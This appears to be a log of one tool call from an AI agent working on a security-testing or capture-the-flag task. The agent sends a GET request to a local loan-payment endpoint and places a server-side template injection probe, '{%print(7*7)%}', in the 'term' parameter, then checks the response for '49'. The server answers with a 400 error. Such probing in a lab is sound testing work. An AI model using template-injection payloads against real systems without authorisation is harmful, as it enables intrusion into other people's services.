# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-14
- **Call ID**: 3JDSF8xzzQF8N3FDmGwGsXuK6MU

## Parameters

Parameter generation took **4.63s**

### Raw AI Response

``````````
{"@action":"call-tool","tool":"do_http_request","params":{"url":"http://127.0.0.1:32848/total_loan_payments","method":"GET","query-params":"principal=10000&payment=212.47&term={%print(7*7)%}","headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","timeout":10,"redirect-times":0,"keyword":"49"}}
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: "49"
method: GET
query-params: principal=10000&payment=212.47&term={%print(7*7)%}
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (325 bytes):
GET /total_loan_payments?principal=10000&payment=212.47&term=%7B%25print%287%2A7%29%25%7D HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 114ns, connect: 285.622µs, server: 5.919797ms, total: 6.980698ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 45)
[info] response packet [size:299] saved to /home/djx/yakit-projects/temp/http-response-265008682.txt
[info] response packet (299 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 06:20:50 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 45

Missing principal, payment or term parameters
[info] searching keyword pattern: 49
``````````

## STDERR

(empty)
